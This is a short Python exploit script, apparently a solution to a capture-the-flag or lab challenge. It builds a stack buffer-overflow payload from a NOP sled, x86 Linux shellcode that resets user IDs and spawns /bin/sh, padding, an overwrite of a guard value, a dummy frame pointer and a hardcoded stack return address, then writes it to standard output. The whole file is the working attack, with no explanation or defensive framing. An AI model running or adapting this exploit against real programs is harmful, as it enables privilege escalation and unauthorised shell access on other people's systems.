import sys

nop_sled = b"\x90" * 200

shellcode = (
    b"\x31\xc0\xb0\x31\xcd\x80\x89\xc3\x89\xc1\x31\xc0\xb0\x46\xcd\x80"
    b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50"
    b"\x53\x89\xe1\x89\xc2\xb0\x0b\xcd\x80"
)

padding = b"A" * (516 - len(shellcode) - len(nop_sled))
overwrite_deadbeef = b"\xef\xcd\x76\x98"
ebp_dummy = b"BBBB"
ret_addr = b"\xe4\xf8\xff\xbf"

payload = nop_sled + shellcode + padding + overwrite_deadbeef + ebp_dummy + ret_addr

sys.stdout.buffer.write(payload)


